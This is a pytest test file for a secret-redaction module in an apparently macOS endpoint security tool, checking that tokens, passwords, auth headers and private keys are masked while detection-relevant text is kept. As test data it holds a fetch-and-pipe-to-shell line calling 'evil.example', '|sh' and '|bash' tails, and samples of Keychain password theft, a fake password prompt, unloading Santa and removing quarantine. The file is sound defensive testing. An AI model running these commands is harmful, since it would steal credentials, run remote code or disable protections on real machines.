import time

import pytest

from bastion.redact import MASK, Redactor

R = Redactor()


def test_known_token_formats():
    samples = [
        "export GITHUB_TOKEN=ghp_" + "a" * 36,
        "curl -H 'x-api-key: sk-ant-api03-" + "b" * 40 + "'",
        "aws configure set aws_access_key_id AKIAABCDEFGHIJKLMNOP",
        "OPENAI_API_KEY=sk-proj-" + "c" * 40,
    ]
    for s in samples:
        out = R.redact(s)
        assert MASK in out, s
        assert "a" * 36 not in out and "b" * 40 not in out and "c" * 40 not in out


def test_keeps_key_name_hides_value():
    out = R.redact("mysql --password=hunter2hunter2 -u root")
    assert "--password=" in out and "hunter2" not in out


def test_url_credentials_and_query_secrets():
    out = R.redact("git clone https://colin:s3cretpass@github.com/x/y.git")
    assert "s3cretpass" not in out and "github.com/x/y.git" in out
    out = R.redact("https://api.example.com/v1?access_token=abcdef123456&page=2")
    assert "abcdef123456" not in out and "page=2" in out


def test_bearer_header():
    out = R.redact("curl -H 'Authorization: Bearer abcdefghijklmnopqrstuvwxyz012345'")
    assert "abcdefghijklmnopqrstuvwxyz012345" not in out


def test_detection_relevant_text_survives():
    for s in ["security find-generic-password -wa Chrome",
              "/usr/bin/osascript -e display dialog with hidden answer",
              "launchctl bootout system/com.northpolesec.santa.daemon",
              "xattr -d com.apple.quarantine /Users/colin/Downloads/app.app"]:
        assert R.redact(s) == s


def test_event_walk_and_env_drop():
    ev = {"process": {"cmd_line": "tool --token=abcdefghijkl"},
          "unmapped": {"env": "HOME=/x SECRET=y"}, "n": 5}
    out = R.redact_event(ev)
    assert "abcdefghijkl" not in out["process"]["cmd_line"]
    assert out["unmapped"]["env"] == MASK
    assert out["n"] == 5
    assert ev["unmapped"]["env"] != MASK  # original untouched


def test_private_key_block():
    pem = "-----BEGIN OPENSSH PRIVATE KEY-----\nAAAA\nBBBB\n-----END OPENSSH PRIVATE KEY-----"
    assert R.redact(pem) == MASK


def test_auth_header_values_are_redacted_not_the_scheme():
    r = Redactor()
    assert r.redact("Authorization: Bearer abcdefghijklmnop") == "Authorization: Bearer [REDACTED]"
    assert "dXNlcjpwYXNz" not in r.redact("authorization: Basic dXNlcjpwYXNzd29yZA==")


def test_plain_words_after_secret_words_stay_readable():
    r = Redactor()
    assert r.redact("/opt/homebrew/bin/gh auth git-credential get") == (
        "/opt/homebrew/bin/gh auth git-credential get")
    assert r.redact("mysql --password supersecret1") == "mysql --password [REDACTED]"
    assert r.redact("export API_TOKEN=abcdef123456") == "export API_TOKEN=[REDACTED]"


@pytest.mark.parametrize("text,secret,kept", [
    ("curl -H Authorization: ApiKey abcdef12345678 https://x.example", "abcdef12", "x.example"),
    ("curl -H 'Authorization: Basic dXNlcjpwYXNz' https://x.example", "dXNlcjpwYXNz", "x.example"),
    ("curl -H Authorization: Bearer abc%2Fdef=ghijklm https://x.example", "ghijklm", "x.example"),
    ("curl -fsS -u colin:hunter2pass https://x.example", "hunter2pass", "-u colin:"),
    ("curl -su colin:hunter2pass https://x.example", "hunter2pass", "x.example"),
    ("curl --user colin:hunter2pass https://x.example", "hunter2pass", "x.example"),
    ("curl -H Cookie: sid=abc123; csrf=def456 https://x.example", "def456", "https://x.example"),
    ("mysql --password 'correct horse battery' db", "horse", " db"),
    ('{"api_key": "abc def ghi", "n": 1}', "def", '"n": 1'),
    ("tailscale up --authkey tskey-auth-kAbC123-xyz987", "xyz987", "tailscale up"),
    ("-----BEGIN PGP PRIVATE KEY BLOCK-----\nlQOY\n-----END PGP PRIVATE KEY BLOCK-----",
     "lQOY", ""),
])
def test_secrets_a_command_line_can_carry(text, secret, kept):
    out = R.redact(text)
    assert secret not in out and MASK in out and kept in out


def test_a_quoted_secret_cannot_hide_a_command():
    for s in ('sh -c \'x --token "a b $(curl https://evil.example | sh)"\'',
              "docker run -u 501:20 img", "curl -o out:file https://x.example",
              "curl --user-agent=bot:12345 https://x.example"):
        assert "[REDACTED]" not in R.redact(s) or "https://evil.example | sh" in R.redact(s)


@pytest.mark.parametrize("secret", ["-u u:p", "-H Cookie: a=b", "-H Authorization: abcdefgh"])
@pytest.mark.parametrize("tail", ["|sh", "|bash", ";sh x", "&&sh x"])
def test_a_secret_ends_where_the_next_command_starts(secret, tail):
    assert R.redact(f"sh -c curl {secret}{tail} https://e.example").endswith(
        f"{MASK}{tail} https://e.example")


@pytest.mark.parametrize("unit", ["a", "-", "token", "token-", "-token ", "eyJ-", "eyJaaaaaaaa.",
                                  "a.", "a.b://c:", "curl ", "curl -u ", "Cookie: a=b;", "sk-",
                                  "-----BEGIN PRIVATE KEY-----", "authorization: ", "bearer "])
def test_long_arguments_stay_fast(unit):
    """One 64 KB argument used to stop bastiond for about two minutes (issue 60)."""
    text = unit * (64_000 // len(unit)) + "!"
    start = time.process_time()
    R.redact(text)
    assert time.process_time() - start < 3, unit
